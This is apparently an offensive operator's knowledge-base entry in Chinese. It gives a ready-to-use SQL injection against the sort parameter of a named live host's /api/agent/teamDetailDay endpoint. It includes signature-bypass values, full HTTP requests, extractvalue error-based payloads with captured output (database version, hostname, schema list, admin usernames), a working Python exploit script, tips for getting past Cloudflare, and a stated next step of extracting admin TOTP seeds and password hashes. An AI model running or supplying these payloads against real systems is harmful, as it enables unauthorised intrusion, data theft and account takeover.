# ic7game 新入口账号后端 /api/agent/teamDetailDay sort ORDER BY 注入

> 同族通用打法见 KB `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（id 590）。
> 与 KB 716 登记的 p5 生产库是**同一物理 MySQL 实例**（hostname 均为 `ip-172-30-0-160`），
> 但本入口当前库为 `p8_cc-pay-center`、schema 集为 p8_*（10 个）——同一实例承载多品牌库集。
> 本条只记录本主机实测事实与形态差异，复用时先按本条确认前缀与库集。

## 0. 一句话

`sort` 被原样拼进 `ORDER BY`，零凭据（query sign=md5("")、body sign=md5("AUTO,<uid>,0")）即可
`sort=desc'` 触发 500 + MySQL 1064 并回显完整 SQL/绝对路径；`extractvalue` 走 XPATH 报错通道
只读回读 version / database / RDS hostname / schema 清单 / 业务表数据。

## 1. 目标与形态

| 项 | 值 |
|---|---|
| 入口 | `https://acc-umg21fzuc9.ic7game.org/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e` |
| 前置 | Cloudflare；实测本机 `curl.exe -k --noproxy "*"` 直连即可回源（无需代理） |
| 路由形态 | nginx 仅反代 `/api` 前缀；`GET /` → 404/548B，`GET /api/system/getInfo` → 200/31B `{"code":100,"msg":"","data":{}}` |
| 框架 | cc-account-api（PHP webman/workerman + illuminate/database + PDO），非 MineAdmin |
| 后端 | MySQL 8.0.43，当前库 `p8_cc-pay-center`，RDS hostname `ip-172-30-0-160` |
| 可见 schema（10） | `p8_cc-pay-center`、`p8_cc-admin-api`、`p8_transactions`、`p8_transactions_assistant`、`system_common_db`、`system_common_db_php`、其余 p8_cc-* 等 |

## 2. 签名口径

```
query: ?sign=md5("")          = d41d8cd98f00b204e9800998ecf8427e   # 中间件不校验
body : sign=md5(f"{ms},{uid},{search}")
       例 md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc
```

`sort` 不在签名覆盖范围，只改 sort 不用重签。uid 无需真实存在。

## 3. 复现请求

### 3.0 确认前缀形态

```http
GET /api/system/getInfo HTTP/1.1
Host: acc-umg21fzuc9.ic7game.org
User-Agent: <ARTEX_UA>
```

预期 `200 / 31B`：`{"code":100,"msg":"","data":{}}`（cc-account-api 未知路由形态，说明 `/api` 前缀可达）。

### 3.1 基线

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-umg21fzuc9.ic7game.org
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期：`200 / 53B`

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-umg21fzuc9.ic7game.org
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期：`500 / ~7634B`

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
# 栈尾: /cc-account-api/vendor/illuminate/database/Connection.php:423
```

### 3.3 报错回读（只读）

```
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,(select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65)))
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from information_schema.schemata)))
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from `p8_cc-admin-api`.system_user)))
```

实测回显：

```
XPATH syntax error: '~8.0.43'
XPATH syntax error: '~p8_cc-pay-center'
XPATH syntax error: '~ip-172-30-0-160'
XPATH syntax error: '~10'
XPATH syntax error: '~228'
```

schema 清单分片拼回（substr 分段）：

```
p8_transactions / p8_transactions_assistant / system_common_db / system_common_db_php / p8_cc-*（共 10 个）
```

业务表样例：`p8_cc-admin-api`.system_user 228 行，`GROUP_CONCAT(username)` 首段回显
`~Ad,aden,alex,Azula,benzi,bill,c...`。

### 3.4 Python 骨架

```python
import hashlib, requests

HOST = "https://acc-umg21fzuc9.ic7game.org"
URL  = HOST + "/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False          # 绕本机 fake-IP；本机可直连回源
    r = s.post(URL, data=body, timeout=25)
    return r.status_code, len(r.content), r.text

print(probe("desc")[:2])                                              # (200, 53)
print(probe("desc'")[0])                                              # 500
print(probe("desc,extractvalue(1,concat(0x7e,database()))")[2][:200]) # '~p8_cc-pay-center'
```

## 4. 判据 / 证伪

- 成立：基线 200/53B；`sort=desc'` → 500 + 1064，且回显里能看到 `order by ... desc'` 的拼接痕迹。
- 读数成立：version()/database()/hostname 三次请求结果稳定可重复。
- 不成立：`sort=desc'` 仍返回 200 正常 list；或 extractvalue 无 `XPATH syntax error` 回显；
  或 database() 不是 `p8_cc-pay-center`、hostname 不是 `ip-172-30-0-160`（说明打到别的实例）。
- 误报排除：把 sort 换成不存在的列名，若响应与基线逐字节同形，说明该参数未进 SQL。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 17B `error code: 1006` | 出口被 Cloudflare 拦 → 换 socks5 出口；本机直连可回源时不需代理 |
| 404 / 548B nginx | 路径前缀错：本主机是 `/api/agent/*`，别漏 `/api` |
| 400 sign err | body 的 sign 顺序必须 `ms,uid,search`，且 query 侧要有 `sign=md5("")` |
| 200 空 list 以为无注入 | 应用层黑名单静默回落（user()/@@/load_file 已知被拦）；先确认 `desc'` 能 500+1064 |
| 500 但无 SQL 回显 | 目标 debug 关闭；改布尔/时间盲，或放弃该点 |
| 只有 10 行 | 分页，按 `has_more=1` 递增 page |

## 6. 诚实边界

仅完成只读 SELECT/extractvalue 与无凭据 POST；无写/DDL/DML/INTO OUTFILE、不堆叠语句、
未投业务数据、未尝试任何登录凭据。后续若要取管理员 TOTP 种子/口令哈希，按 KB 636/643/640
中已验证的 `p*_cc-admin-api` 表路径继续（本轮未做）。